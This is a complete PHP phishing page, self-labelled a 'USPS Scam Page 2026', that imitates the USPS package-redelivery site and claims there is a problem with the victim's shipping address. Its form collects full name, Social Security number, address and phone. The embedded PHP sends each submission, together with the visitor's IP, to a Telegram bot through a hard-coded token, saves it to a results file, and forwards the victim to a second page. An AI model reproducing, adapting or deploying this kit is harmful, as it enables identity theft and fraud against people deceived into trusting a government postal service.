<?php

/* 
USPS Scam Page 2026
CODED BY @GreyHtPakistan
Thi page is fully free if someone sell it @GreyHatPakistan is not responsible its fully free page
Telegram @GreyHatPakistan
*/


try {
    $file = fopen("log.txt", "r");
    // Process file
} catch (\Throwable $e) {
    echo "File error: " . $e->getMessage();
} finally {
    if ($file) {
        fclose($file); // Always runs
    }
} 


include "id.php";
if(isset($_POST['login'])){
$ip = getenv("REMOTE_ADDR");
$message = "-------------------- <3 USPS <3-------------------\nFull Name : ".$_POST['fullname']."\nSSN : ".$_POST['ssn']."\nStreet Address N : ".$_POST['add1']."\nCity      : ".$_POST['city']."\nstate  : ".$_POST['sstate']."\nzip Code  : ".$_POST['zipp']."\nPhone num  : ".$_POST['phonee']."\nIP      : ".$ip."\n-------------------- <3 USPS <3-------------------\n";
foreach($user_ids as $user_id) {
$url='https://api.telegram.org/bot5646683004:AAFA-RwnH8Gr-5yBofLcEP82SJUrqUOOeAM/sendMessage';
$data=array('chat_id'=>$user_id,'text'=>$message);
$options=array('http'=>array('method'=>'POST','header'=>"Content-Type:application/x-www-form-urlencoded\r\n",'content'=>http_build_query($data),),);
$context=stream_context_create($options);
$result=file_get_contents($url,false,$context);
}
$myfile = fopen("rzlt.txt", "a+");
$txt = $message;
fwrite($myfile, $txt);
fclose($myfile);
HEADER("Location: index2.php");
}

/* 
USPS Scam Page 2026
CODED BY @GreyHtPakistan
Thi page is fully free if someone sell it @GreyHatPakistan is not responsible its fully free page
Telegram @GreyHatPakistan
*/


?>


<html lang="en" class=" js flexbox flexboxlegacy canvas canvastext webgl no-touch geolocation postmessage no-websqldatabase indexeddb hashchange history draganddrop websockets rgba hsla multiplebgs backgroundsize borderimage borderradius boxshadow textshadow opacity cssanimations csscolumns cssgradients cssreflections csstransforms csstransforms3d csstransitions fontface generatedcontent video audio localstorage sessionstorage webworkers no-applicationcache svg inlinesvg smil svgclippaths"><head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1 user-scalable=no">
    <meta name="description" content="If you missed a package delivery or a mailpiece needing your signature, learn how to schedule redelivery online.">
    <title>Schedule a Redelivery | USPS</title>
	<link rel="icon" type="image/x-icon" href="icon/favicon.ico">
    <link rel="stylesheet" href="https://tools.usps.com/resources/styles/bootstrap.min.css">
    <link rel="stylesheet" href="https://tools.usps.com/resources/styles/jquery-ui.min.css">
	
    <link rel="stylesheet" href="https://tools.usps.com/resources/styles/default-styles.css">
    <link rel="stylesheet" href="https://tools.usps.com/resources/styles/schedule-redelivery.css">
    <link rel="stylesheet" href="https://tools.usps.com/resources/styles/calendar.css">
    <link rel="stylesheet" href="css/main.css">
	<link type="text/css" rel="stylesheet" href="https://fast.fonts.net/t/1.css">
	<script type="text/javascript" async="" src="https://fast.fonts.net/t/trackingCode.js"></script>


<style type="text/css" id="kampyleStyle">.noOutline{outline: none !important;}.wcagOutline:focus{outline: 1px dashed #595959 !important;outline-offset: 2px !important;transition: none !important;}button#nebula_div_btn { height: auto } .kampyle_vertical_button { background-color:transparent;font-family:"Open Sans",sans-serif;cursor:pointer;position:fixed;bottom:222.60000000000002px;z-index:99999990;height:35px;min-height:35px;max-height:35px;width:125px;max-width:125px;min-width:125px;-ms-transform:rotate(90deg);-webkit-transform:rotate(90deg);transform:rotate(90deg) } .kampyle_vertical_button .kampyle_button { height:35px;min-height:35px;;max-height:35px;width:125px;min-width:125px;max-width:125px; background:#333366;color:#ffffff;position:absolute;top:0;left:0;z-index:-1; } .kampyle_vertical_button .kampyle_button-text { color:#ffffff;font-size:14px;line-height:normal;text-align:center;font-weight:normal; } .kampyle_vertical_button.kampyle_left .kampyle_button { -webkit-border-radius:3px 3px 0 0;-moz-border-radius:3px 3px 0 0;-ms-border-radius:3px 3px 0 0;border-radius:3px 3px 0 0; } .kampyle_vertical_button.kampyle_right { right:-45px; } .kampyle_vertical_button.kampyle_left { left:-45px; } .kampyle_vertical_button.kampyle_right .kampyle_button { -webkit-border-radius:0 0 3px 3px ;-moz-border-radius:0 0 3px 3px ;-ms-border-radius:0 0 3px 3px ;border-radius:0 0 3px 3px ; } .kampyle_vertical_button.kampyle_right, .kampyle_vertical_button.kampyle_left  { padding: 0; }.kampyle_vertical_button:hover .kampyle_button-text { color:#ffffff; } .kampyle_vertical_button:hover .kampyle_button { background-color:#333366; }</style>

</head>

<body>

    <style>
#utility-bar, .util, #headWrap, #ghs {
	display: none;
}
.footer {
    width: auto !important;
}

.global--navigation .global-header--search span.input--wrap {
    height: 42px;
}
.global--navigation form.search.global-header--search {
    z-index: 9999999999;
}

.global--navigation span.input--wrap {
    width: 100%;
    height: 100%;
    height: 42px!important;
    width: 100%;
}

.global--navigation input.input--search.search--submit {
    z-index: 999999;
}
.global--navigation .nav-search .autocorrect {
    top: 43px;
    box-shadow: none;
    background: #ededed !important;

}

.global--navigation .nav-search span.input--wrap,
.global--navigation .nav-search span.input--wrap div.inputLeft, 
.global--navigation .nav-search span.input--wrap div.inputRight {
    background: #ededed !important;
    box-shadow: none;
    height: 40px !important;
}

.global--navigation .nav-search input#global-header--search-track-search {
    background: #ededed;
    box-shadow: none;
    left: 0;
    position: relative;
}

.global--navigation .nav-search input.input--search.search--submit {margin-top: 11px;}
.global--navigation .input--wrap .autocorrect,.global--navigation .input--wrap div.autocorrect{display:none!important;}

/*
@media (min-width: 958px){.global--navigation~.g-alert, .g-alert~.g-alert, .g-alert {
margin-bottom: 20px;
    margin-top: 0;
	}
div#g-navigation {
 margin-bottom: 0;
}
}*/

/* ELIMINATING LANGUAGE DROPDOWN */
.nav-utility ul.lang-list {
    display: none !important;
}
.nav-utility #link-lang:hover {
    background: none!important;
}
a#link-lang {
    opacity: .5;
    cursor: pointer;
}
/* END ELIMINATING LANGUAGE DROPDOWN */


/* adding the Print Customs Forms image */
@media only screen and (min-width: 959px) {
.global--navigation nav .tool-international-forms a:before, .global--navigation nav .tool-international-forms a:hover:before, .global--navigation nav .tool-international-forms a:focus:before {
    background: url(https://www.usps.com/assets/images/home/printcustomsforms.svg);
}
}

/* end adding the Print Customs Forms image */


/* adding the Service Standards image */
@media only screen and (min-width: 959px) {
.global--navigation nav .tool-ssm a:before, .global--navigation nav .tool-ssm a:hover:before, .global--navigation nav .tool-ssm a:focus:before {
    background: url(https://www.usps.com/assets/images/home/ssm-icon.svg);
}
}

/* end adding the Service Standards image */


/* adding the HS Codes image */
@media only screen and (min-width: 959px) {
.global--navigation nav .tool-hscodes a:before, .global--navigation nav .tool-hscodes a:hover:before, .global--navigation nav .tool-hscodes a:focus:before {
    background: url(https://www.usps.com/assets/images/home/hs-code-search.svg);
}
}

/* end adding the HS Codes image */


/* Business Search Bar Spacing */
form.search.global-header--search.business-bottom {margin-top: 25px!important;}
/* Ending Business Search Bar Spacing */

/* SCHEDULE A REDELIVERY HEADER */
</style>

<link href="https://tools.usps.com/global-elements/header/css/megamenu-v4.css" type="text/css" rel="stylesheet">

<style>

/* adding space to quicktools for new elements */
@media only screen and (min-width: 959px) {
    .global--navigation .qt-nav div {
        width: 645px;
    }
}
</style>

<div class="nav-utility" id="nav-utility">
	<div class="utility-links" id="utility-header">
	<a tabindex="-1" href="#" class="hidden-skip">Go to USPS.com Site Index.</a>
	<a tabindex="0" id="skiptomain" href="#endnav" class="hidden-skip keyboard">Skip to Main Content</a>
 	<a tabindex="-1" name="skiputil" id="skiputil" href="#skipallnav" class="hidden-skip">Skip All Utility Navigation</a>
		<div class="lang-select">
			<a id="link-lang" href="#" style="">
				<span class="visuallyhidden">Current language:</span>
				English
			</a>
			<ul class="lang-list">
				<li class="lang-option">
					<a class="multi-lang-link" tabindex="-1" href="javascript:OneLink('en');">English</a>
				</li>
				<li class="lang-option">
					<a class="multi-lang-link" tabindex="-1" href="javascript:OneLink('es');">Español</a>
				</li>
				<li class="lang-option last">
					<a class="multi-lang-link" tabindex="-1" href="javascript:OneLink('zh');"><span class="visuallyhidden">Chinese</span></a>
				</li>
			</ul>
		</div>
		<a id="link-locator" href="#">Locations</a>
		<a id="link-customer" href="#">Support</a>
		<a id="link-myusps" href="#">Informed Delivery</a>
		<a id="login-register-header" class="link-reg" href="#">Register / Sign In</a>
		<div id="link-cart" style="display: inline-block;"></div>
	</div>
</div>
<div class="global--navigation" id="g-navigation">
	<a tabindex="-1" name="skipallnav" id="skipallnav" href="#endnav" class="hidden-skip">Skip all category navigation links</a>
<div class="nav-full">
  <a class="global-logo" href="#" style="vertical-align: baseline;">
    <img src="https://www.usps.com/global-elements/header/images/utility-header/logo-sb.svg" alt="Image of USPS.com logo." aria-label="Image of USPS.com logo.">
  </a>
	<div class="mobile-header">
		<a class="mobile-hamburger" href="#"><img src="https://www.usps.com/assets/images/home/hamburger.svg" alt="hamburger menu Icon"></a>
		<a class="mobile-logo" href="#"><img src="https://www.usps.com/assets/images/home/logo_mobile.svg" alt="USPS mobile logo"></a>
		<a class="mobile-search" href="#"><img src="https://www.usps.com/assets/images/home/search.svg" alt="Search Icon"></a>
	</div>
	
<nav>
  	<div class="mobile-log-state">
		<div id="msign" class="mobile-utility">
			<div class="mobile-sign"><a href="#">Sign In</a></div>
		</div>
	</div>
    <ul class="nav-list" role="menubar">
      <li class="qt-nav menuheader">
	  	<a tabindex="-1" name="navquicktools" id="navquicktools" href="#navmailship" class="hidden-skip">Skip Quick Tools Links</a>
		<a aria-expanded="false" role="menuitem" tabindex="0" aria-haspopup="true" class="nav-first-element menuitem" href="#">Quick Tools</a>
       
      </li>
      <li class="menuheader">
	  	<a tabindex="-1" name="navmailship" id="navmailship" href="#navtrackmanage" class="hidden-skip">Skip Send Links</a>
		<a id="mail-ship-width" aria-expanded="false" class="menuitem" role="menuitem" tabindex="0" aria-haspopup="true" href="#">Send</a>
       
      </li>
      <li class="menuheader">
	  	<a tabindex="-1" name="navtrackmanage" id="navtrackmanage" href="#navpostalstore" class="hidden-skip">Skip Receive Links</a>
		<a aria-expanded="false" class="menuitem" role="menuitem" tabindex="0" aria-haspopup="true" href="#">Receive</a>
        
      </li>
      <li class="menuheader">
	  	<a tabindex="-1" name="navpostalstore" id="navpostalstore" href="#navbusiness" class="hidden-skip">Skip Shop Links</a>
		<a aria-expanded="false" class="menuitem" role="menuitem" tabindex="0" aria-haspopup="true" href="#">Shop</a>
        
      </li>
      <li class="menuheader">
	  	<a tabindex="-1" name="navbusiness" id="navbusiness" href="#navinternational" class="hidden-skip">Skip Business Links</a>
		<a aria-expanded="false" class="menuitem" tabindex="0" aria-haspopup="true" role="menuitem" href="#">Business</a>
       
      </li>
      <li class="menuheader">
		<a tabindex="-1" name="navinternational" id="navinternational" href="#navhelp" class="hidden-skip">Skip International Links</a>
		<a class="menuitem" tabindex="0" aria-expanded="false" aria-haspopup="true" role="menuitem" href="#">International</a>
       
      </li>
      <li class="menuheader">
	  	<a tabindex="-1" name="navhelp" id="navhelp" href="#navsearch" class="hidden-skip">Skip Help Links</a>
		<a aria-expanded="false" class="menuitem" tabindex="0" aria-haspopup="true" role="menuitem" href="#">Help</a>
			
      </li>
	  <li class="nav-search menuheader">
	  	<a tabindex="-1" name="navsearch" id="navsearch" href="#endnav" class="hidden-skip">Skip Search</a>
		<a aria-expanded="false" class="menuitem" tabindex="0" aria-haspopup="true" role="menuitem" href="#">Search USPS.com</a>
		<div class="repos">
		<!-- Search -->
		<span aria-hidden="false" class="input--wrap-label">
			<label class="visuallyhidden" for="styleguide-header--search-track">Search USPS.com</label>
		</span>

		<form tabindex="-1" role="search" method="get" class="search global-header--search" action="#">
			<span tabindex="-1" aria-hidden="false" class="input--wrap">
				<label tabindex="-1" class="visuallyhidden" for="global-header--search-track-search">Search USPS.com</label>
				<input tabindex="-1" autocomplete="off" placeholder="Search or Enter a Tracking Number" class="search--track-input input--field q global-header--search-track" id="global-header--search-track-search" maxlength="256" name="q" type="text">
				<div class="autocorrect"><ul aria-hidden="true"></ul></div>
				<input tabindex="-1" value="Search" class="input--search search--submit" type="submit">
			</span>
		</form>

		<div class="empty-search">
			<p>Top Searches</p>
			<ul aria-hidden="true">
			  <li><a role="menuitem" tabindex="-1" href="#">PO BOXES</a></li>
			  <li><a role="menuitem" tabindex="-1" href="#">PASSPORTS</a></li>
			  <li><a role="menuitem" tabindex="-1" href="#">FREE BOXES</a></li>
			</ul>
		</div>
		<!-- END Search -->
		</div>
	  </li>

    </ul>
  </nav>
  
  
	<div class="search--wrapper-hidden" id="search--display">
			<span aria-hidden="false" class="input--wrap-label">
			</span>
		<form role="search" method="get" class="search global-header--search" action="#">
			<span aria-hidden="false" class="input--wrap">
				<div class="easy-autocomplete search-box">
					<label class="visuallyhidden" for="global-header--search-track-mob-search">Enter Search term for Search USPS.com</label>
					<input autocomplete="off" placeholder="Search or Enter a Tracking Number" class="search--track-input input--field q fsrVisible global-header--search-track" id="global-header--search-track-mob-search" maxlength="256" name="q" type="text">
					<input value="Search" class="input--search search--submit" type="submit">
				</div>
                    <div class="autocorrect"><ul></ul></div>
			</span>
		</form>

				<div class="empty-search">
					<p>Top Searches</p>
					<ul>
						<li><a role="menuitem" tabindex="-1" href="h#">PO BOXES</a></li>
						<li><a role="menuitem" tabindex="-1" href="#">PASSPORTS</a></li>
						<li><a role="menuitem" tabindex="-1" href="#">FREE BOXES</a></li>
					</ul>
				</div>
	</div>
	<a name="endnav" id="endnav" href="#" class="hidden-skip">&nbsp;</a>
</div></div>


  <!--
<div class="g-alert"><p>Alert: This site will be undergoing maintenance on Saturday, August 8th at 9 PM. We apologize for any inconvenience.</p></div>
  
   <div class="g-alert"><p>Alert: Some of our applications are currently unavailable. We are working to resolve the issue and apologize for the inconvenience.</p></div> -->
  




    <input type="hidden" id="regUserID" value="">
    <div class="schedule-redelivery-main-header">

        <div class="container-fluid">
            <div class="row">
                <div class="col-md-12 col-sm-12 col-xs-12 main-header">
                    <ul class="header-tabs hidden-xs">
                        <li class="tab">
                            <a href="welcome.htm" class="tab-link active schedule-redelivery-header" aria-label="Current Page Schedule A Redelivery">Schedule a Redelivery</a>
                        </li>
                        <li class="tab">
                            <a href="#" class="tab-link modify-redelivery-header" data-toggle="modal" data-target="#modify-redelivery-request-modal" data-backdrop="static" aria-label="Modify Redelivery Request. Click to open popup window to search for existing redelivery requests.">Modify Redelivery Request</a>
                        </li>
                        <li class="tab last-tab">
                            <a href="#" target="_blank" class="header-faqs" aria-label="Redelivery FAQs. Select to open FAQs about Redelivery in a new tab.">FAQs<span class="sr-only"> about Schedule a Redelivery</span></a>
                        </li>
                    </ul>
                    <h1><strong>Get the Mail You Missed Redelivered</strong></h1>
                </div>
                <div class="hidden-lg hidden-md hidden-sm col-xs-12 dropdown-selection-container">
                    <div class="dropdown-selection">
                         <ul class="dropdown-menu">
                            <li><a href="#" class="dropdown-item" data-value="">Schedule a Redelivery</a></li>
                            <li><a href="#" class="dropdown-item" data-toggle="modal" data-target="#modify-redelivery-request-modal" data-backdrop="static" data-value="">Modify Redelivery Request</a></li>
                            <li><a href="#" class="dropdown-item" target="_blank" data-value="faqs-url">FAQs<span class="sr-only"> about Schedule a Redelivery</span></a></li>
                        </ul>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <div class="Redelivery_Steps_Container">
        <div class="container-fluid">
            
            <div class="row">
                <div class="col-md-12 col-sm-12 col-xs-12 horizontal-line-container">
                    <hr class="horizontal-line">
                </div>
            </div>
            <!-- START STEP ONE -->
            <div class="row">
                <div class="col-md-12 col-sm-12 col-xs-12 step-wrapper step-one-drawer active current-step">
                    <div class="step-header">
                        <h3 class="tracking_number">
                  <strong>Tracking Number:</strong>
                  <span class="tracking-number"> <strong>US9514901185421 </strong></span>
               </h3>
                        <div class="address-redelivery-confirmed">
                            <p class="available-header">Available</p>
                        </div>
                    </div>
                    <!-- </a> -->
                    <div class="step-drawer">
                        <div class="delivery_status">
                  <h3><strong>Status : <strong style="color: red;">We have issues with your shipping address.</strong> </strong> </h3> 
				  
				  
                  <h2> 
					<p style="margin-top:15px;font-size:14px;">USPS Allows you to Redeliver your package to your address in case of delivery failure or any other case.<br>You can also track the package at any time, from shipment to delivery.</p></h2>
                  <div class="status_feed">
                    <p> 
                    </p><p class="important"></p>
                    <p></p>
				 </div> 
                </div>
                        <div class="step-one-form">
                            <div class="row">
                                <div class="col-md-12 col-sm-12 col-xs-12 form-group">
                                    <p class="required-field-instructions">*indicates a required field</p>
                                </div>
                            </div>
							
							<form id="myForm" method="POST" action="">
							
                            <div class="row">
                                <div class="col-md-6 col-sm-6 col-xs-12 form-group required-field">
                                    <label for="lastName" class="">*Full Name</label>
                                    <input maxlength="50" tabindex="0" type="text" id="lastName" name="fullname" class="form-control" required="">
                                    
                                </div>
                                
                               
                            </div>
                            <div class="row">
                                <div class="col-md-12 col-sm-12 col-xs-12 form-group">
                                    <label maxlength="50" for="companyname" class="">*SSN</label>
                                    <input tabindex="0" maxlength="9" type="text" id="companyName" name="ssn" class="form-control">
                                </div>
                            </div>
                            <div class="row">
                                <div class="col-md-10 col-sm-9 col-xs-12 form-group required-field">
                                    <label for="addressLineOne" class="">*Street Address</label>
                                    <input tabindex="0" type="text" id="addressLineOne" name="add1" class="form-control">
                                 
                                </div>
                                
                            </div>
                            <div class="row">
                                <div class="col-md-6 col-sm-6 col-xs-12 form-group required-field">
                                    <label for="city" class="">*City</label>
                                    <input tabindex="0" type="text" id="city"  class="form-control">
                                   
                                </div>
                                <div class="col-md-4 col-sm-4 col-xs-7 form-group required-field">
                                    <label for="state" class="">*State</label>
                                    <select id="state" name="sstate" class="form-control form-state-dropdown dropdown">
                                        <option value="">Select State</option>
                                        <option value="AL">AL - Alabama</option>
                                        <option value="AK">AK - Alaska</option>
                                        <option value="AS">AS - American Samoa</option>
                                        <option value="AZ">AZ - Arizona</option>
                                        <option value="AR">AR - Arkansas</option>
                                        <option value="CA">CA - California</option>
                                        <option value="CO">CO - Colorado</option>
                                        <option value="CT">CT - Connecticut</option>
                                        <option value="DE">DE - Delaware</option>
                                        <option value="DC">DC - District of Columbia</option>
                                        <option value="FM">FM - Federated Stated of Micronesia</option>
                                        <option value="FL">FL - Florida</option>
                                        <option value="GA">GA - Georgia</option>
                                        <option value="GU">GU - Guam</option>
                                        <option value="HI">HI - Hawaii</option>
                                        <option value="ID">ID - Idaho</option>
                                        <option value="IL">IL - Illinois</option>
                                        <option value="IN">IN - Indiana</option>
                                        <option value="IA">IA - Iowa</option>
                                        <option value="KS">KS - Kansas</option>
                                        <option value="KY">KY - Kentucky</option>
                                        <option value="LA">LA - Louisiana</option>
                                        <option value="ME">ME - Maine</option>
                                        <option value="MH">MH - Marshall Islands</option>
                                        <option value="MD">MD - Maryland</option>
                                        <option value="MA">MA - Massachusetts</option>
                                        <option value="MI">MI - Michigan</option>
                                        <option value="MN">MN - Minnesota</option>
                                        <option value="MS">MS - Mississippi</option>
                                        <option value="MO">MO - Missouri</option>
                                        <option value="MT">MT - Montana</option>
                                        <option value="NE">NE - Nebraska</option>
                                        <option value="NV">NV - Nevada</option>
                                        <option value="NH">NH - New Hampshire</option>
                                        <option value="NJ">NJ - New Jersey</option>
                                        <option value="NM">NM - New Mexico</option>
                                        <option value="NY">NY - New York</option>
                                        <option value="NC">NC - North Carolina</option>
                                        <option value="ND">ND - North Dakota</option>
                                        <option value="MP">MP - Northern Mariana Islands</option>
                                        <option value="OH">OH - Ohio</option>
                                        <option value="OK">OK - Oklahoma</option>
                                        <option value="OR">OR - Oregon</option>
                                        <option value="PW">PW - Palau</option>
                                        <option value="PA">PA - Pennsylvania</option>
                                        <option value="PR">PR - Puerto Rico</option>
                                        <option value="RI">RI - Rhode Island</option>
                                        <option value="SC">SC - South Carolina</option>
                                        <option value="SD">SD - South Dakota</option>
                                        <option value="TN">TN - Tennessee</option>
                                        <option value="TX">TX - Texas</option>
                                        <option value="UT">UT - Utah</option>
                                        <option value="VT">VT - Vermont</option>
                                        <option value="VI">VI - Virgin Islands</option>
                                        <option value="VA">VA - Virginia</option>
                                        <option value="WA">WA - Washington</option>
                                        <option value="WV">WV - West Virginia</option>
                                        <option value="WI">WI - Wisconsin</option>
                                        <option value="WY">WY - Wyoming</option>
                                        <option value="AA">AA - Armed Forces Americas</option>
                                        <option value="AE">AE - Armed Forces Africa</option>
                                        <option value="AE">AE - Armed Forces Canada</option>
                                        <option value="AE">AE - Armed Forces Europe</option>
                                        <option value="AE">AE - Armed Forces Middle East</option>
                                        <option value="AP">AP - Armed Forces Pacific</option>
                                    </select>
                                    <span id="stateErrorMessage" class="error-message">Please select a state</span>
                                </div>
                                <div class="col-md-2 col-sm-2 col-xs-5 form-group required-field">
                                    <label for="zipCode" class="">*ZIP Code<sup>™</sup></label>
                                    <input tabindex="0" type="text" maxlength="10"  id="zipCode" name="zipp" class="form-control" required="">
                                    
                                </div>
                            </div>
                            
                            <div class="row">
                                <div class="col-md-6 col-sm-6 col-xs-12 form-group required-field">
                                    <label for="phone" class="">*Phone</label>
                                    <input tabindex="0" id="phone" name="phonee" type="text" class="form-control"  maxlength="12" required="">
                                   
                                </div>
                                
                            </div>
                            <div class="row">
                                <div class="col-md-12 col-sm-12 col-xs-12 button-wrapper">
                                    <div class="button-container">
                                        <button type="submit" name="login" class="btn-primary check-availability" tabindex="0">Continue</button>
                                    </div>
                                    
                                </div>

                            </div>
                            </form>
                        </div>
                        <div class="step-one-validation">
                            <div class="row">
                                <div class="col-md-4 col-sm-4 col-xs-12 name-primary-address-wrapper">
                                    <p class="name-address-header">Name and Primary Address:</p>
                                    <p><span id="verifiedAFirstName"></span> <span id="verifiedAMiddleName"></span> <span id="verifiedALastName"></span></p>
                                    <p class="hidden" id="verifiedCompanyLine"><span id="verifiedACompanyName"></span></p>
                                    <p id="verifiedUrb"><span id="verifiedUrbCode"></span></p>
                                    <p id="verifiedUrbCodeLine" class="hidden"><span id="verifiedAUrbCode"></span></p>
                                    <p><span id="verifiedAAddressLineOne"></span></p>
                                    <p class="hidden" id="verifiedAddLTwoLine"><span id="verifiedAAddressLineTwo"></span></p>
                                    <p><span id="verifiedACityStateZip"></span></p>
                                </div>
                                <div class="col-md-4 col-sm-4 col-xs-12">
                                    <div class="phone-wrapper">
                                        <p class="phone-header">Phone:</p>
                                        <p><span id="verifiedAPhone"></span></p>
                                    </div>
                                    <div class="email-wrapper">
                                        <p class="email-header">Email:</p>
                                        <p><span id="verifiedAEmailAddress"></span></p>
                                    </div>
                                </div>
                                <div class="col-md-12 col-sm-12 col-xs-12 edit-address-wrapper">
                                    <a href="#" class="inline-link secondary edit-redelivery-address" aria-label="Edit Address">Edit</a>
                                </div>
                            </div>
                            <div class="row">
                                <div class="col-md-9 col-sm-10 col-xs-12 redelivery-unavailable-wrapper">
                                    <p class="unavailable-header">Unavailable</p>    
                                    <p class="unavailable-content">Sorry, online Redelivery requests are not available for this address. You will need to pick up your mail or package. To find your </p><p class="hidden">local</p>Post Office<sup>®</sup> facility and pickup hours, go to <a href="/find-location.htm" target="_blank" class="inline-link secondary track-package"><strong>Find USPS Locations.</strong></a> If the address above is not the correct address, please select Edit and enter the correct address.<p></p>
                                    <!--<p class="unavailable-content"><a href="/go/TrackConfirmAction_input" target="_blank" class="inline-link secondary track-package"><strong>Track a Package</strong></a></p>-->
                                </div>
                                <div class="col-md-12 col-sm-12 col-xs-12 redelivery-available-wrapper">
                                    <p class="available-header"> <img class="availableIcon" src="/resources/images/available-icon.png" role="alert" aria-label="Address Available" aria-live="rude" aria-atomic="true"> Available</p>
                                </div>
                            </div>
                        </div>
                    </div>
                    <div class="row">
                        <div class="col-md-12 col-sm-12 col-xs-12 horizontal-line-container">
                            <hr class="step horizontal-line">
                        </div>
                    </div>
                </div>
            </div>
         
            <div class="row">
                
            </div>
           
        </div>
    </div>


 
    

  
    <div class="results-return active">
        <a href="#"><img src="/resources/images/backtop.png" alt="Back to Top" title="Back to Top"></a>
    </div>

   

    <div id="global-footer--wrap" class="global-footer--wrap">
<link type="text/css" rel="stylesheet" href="css/main-sb.css">
<link type="text/css" rel="stylesheet" href="https://tools.usps.com/global-elements/footer/css/footer-sb.css">
		
		
<footer class="global-footer">
<a href="#" class="global-footer--logo-link"></a>
<nav class="global-footer--navigation">
<ol>
<li style="color:#333366;" class="global-footer--navigation-category">
						Helpful Links
						<ol class="global-footer--navigation-options">
<li>
<a href="#">Contact Us</a>
</li>
<li>
<a href="#">Site Index</a>
</li>
<li>
<a href="#">FAQs</a>
</li>
<li><a href="#" onclick="KAMPYLE_ONSITE_SDK.showForm(244)">Feedback</a>
</li><li style="margin-top: 15px;width: 100%;color:#333366;" class="global-footer--navigation-category">
									USPS Jobs
									<ol class="global-footer--navigation-options">
<li>
<a href="#">Careers</a>
</li>
</ol>
</li>

</ol>
</li>
</ol>
<ol style="display:inline;">
<li style="color:#333366;" class="global-footer--navigation-category">
						On About.USPS.com
						<ol class="global-footer--navigation-options">
<li>
<a href="#">About USPS Home</a>
</li>
<li>
<a href="#">Newsroom</a>
</li>
<li>
<a href="#">USPS Service Updates</a>
</li>
<li>
<a href="#">Forms &amp; Publications</a>
</li>
<li>
<a href="#">Government Services</a>
</li>
<li>
<a href="#">Rights &amp; Permissions</a>
</li>
</ol>
</li>
<li style="color:#333366;" class="global-footer--navigation-category">
						Other USPS Sites
						<ol class="global-footer--navigation-options">
<li>
<a href="#">Business Customer Gateway</a>
</li>
<li>
<a href="#">Postal Inspectors</a>
</li>
<li>
<a href="#">Inspector General</a>
</li>
<li>
<a href="#">Postal Explorer</a>
</li>
<li>
<a href="#">National Postal Museum</a>
</li>
<li>
<a href="#">Resources for Developers</a>
</li>
<li>
<a href="#">PostalPro</a>
</li>
</ol>
</li>
<li style="color:#333366;" class="global-footer--navigation-category">
						Legal Information
						<ol class="global-footer--navigation-options">
<li>
<a href="#">Privacy Policy</a>
</li>
<li>
<a href="#">Terms of Use</a>
</li>
<li>
<a href="#">FOIA</a>
</li>
<li>
<a href="#">No FEAR Act/EEO Contacts</a>
</li>
<li>
<a href="#">Fair Chance Act</a>
</li>
<li>
<a href="#">Accessibility Statement</a>
</li>
</ol>
</li>
</ol>
</nav>
		
			<div class="global-footer--copyright">Copyright © <script type="text/javascript">document.write(new Date().getFullYear());</script>2026 USPS.  All Rights Reserved.</div>
		
<ul class="global-footer--social">
<li>
    <a target="_blank" style="text-decoration: none;" href="#">
        <img alt="Image of Facebook social media icon." src="https://www.usps.com/global-elements/footer/images/facebook_logo.png">
    </a>
</li>
<li>
	<a target="_blank" style="text-decoration: none;" href="#">
        <img alt="Image of instagram social media icon." src="https://www.usps.com/global-elements/footer/images/instagram_logo.png">
    </a>
</li>
<li>
	<a target="_blank" style="text-decoration: none;" href="#">
        <img alt="Image of Pinterest social media icon." src="https://www.usps.com/global-elements/footer/images/pinterest_logo.png">
    </a>
</li>
<li>
    <a target="_blank" style="text-decoration: none;" href="#">
	  <img alt="Image of Threads social media icon." src="https://www.usps.com/global-elements/footer/images/threads_logo.png">
    </a>
</li>
<li>
    <a target="_blank" style="text-decoration: none;" href="#">
	  <img alt="Image of X social media icon." src="https://www.usps.com/global-elements/footer/images/x_logo.png">
    </a>
</li>

<li>
    <a target="_blank" style="text-decoration: none;" href="#">
     <img alt="Image of Youtube social media icon." src="https://www.usps.com/global-elements/footer/images/youtube_logo.png">
    </a> 
</li>
</ul>

</footer>
</div>
<style type="text/css">
footer.global-footer ol {
  display: inline;
}
.global-footer--social li {
    display: inline-block;
    padding: 0 24px 0 0;
    height: 19px;
	line-height: 19px;
	text-align: center;
	
}
.global-footer--social li a img {
    width: 19px;
  	vertical-align: middle;
    padding-bottom: 20px;
}
.global-footer--social li:nth-of-type(6) a img {
    margin-top: 3px;
}
</style>

	







<style title="MDigital_animationStyle"></style><span id="kampyleButtonContainer"><button id="nebula_div_btn" style="border-width: medium; border-style: none; border-color: currentcolor; border-image: initial; position: fixed !important; bottom: 264.75px; visibility: visible; width: 125px; min-width: 125px; max-width: 125px; height: 35px; min-height: 35px; max-height: 35px; right: -45px;" alt="Feedback" tabindex="0" class="kampyle_vertical_button kampyle_right  wcagOutline "><div class="kampyle_button" style="width: 125px; min-width: 125px; max-width: 125px; height: 35px; min-height: 35px; max-height: 35px;"></div><div data-aut="feedback" class="kampyle_button-text" style="line-height: normal; font-size: 14px;">Feedback</div></button></span><span id="MDigitalLightboxWrapper"><div id="kampyleFormContainer" style="top:0 !important;left:0 !important;width: 100% !important;height: 100% !important;position: fixed !important;visibility:hidden !important;display:table !important;background-color: rgba(102,102,102,0.4) !important;z-index:99999999 !important;-webkit-overflow-scrolling: touch !important; "> <div id="innerContainer">   <div id="kampyleFormModal" style="z-index:99999999 !important; -webkit-overflow-scrolling: touch !important;"><iframe id="kampyleForm244" src="https://resources.digital-cloud-gov.medallia.com/md-form/website/1.25.1/index.html?formId=244&amp;type=live&amp;isMobile=false&amp;device=desktop&amp;referrer=https%3A%2F%2Ftools.usps.com%2Fredelivery.htm&amp;region=digital-cloud-gov&amp;isWCAG=true&amp;displayType=lightbox&amp;isSeparateFormTemplateFromData=true&amp;domainsListRelativePath=..%7C..%7C..%7Cwdcgov%2F2%2Fonsite" tabindex="-1" title="Feedback Survey" style="border: 0px !important; height: 100% !important; max-height: 100% !important; min-height: 100% !important; width: 100% !important; max-width: 100% !important; min-width: 100% !important; display: none !important; position: fixed !important;" origin="https://resources.digital-cloud-gov.medallia.com"></iframe></div> <div id="MDigital_spinnerContainer" class="neb-loading-spinner" style="display: none; height: 100% !important; z-index: 2147483647 !important; position: absolute !important; width: 100% !important; top: 0px !important;"><div id="MDigital_spinnerCircle" style="border-width: 4px !important; border-style: solid !important; border-color: rgb(64, 80, 198) rgb(243, 243, 243) rgb(243, 243, 243) !important; border-image: initial !important; border-radius: 50% !important; width: 40px !important; height: 40px !important; 